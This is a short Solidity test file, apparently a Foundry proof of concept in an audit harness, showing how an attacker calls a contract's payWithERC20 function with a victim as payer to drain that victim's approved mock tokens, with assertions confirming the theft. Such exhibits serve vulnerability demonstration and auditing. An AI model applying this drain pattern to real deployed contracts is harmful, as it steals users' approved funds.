// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 attackerBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, amount, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
    }
}
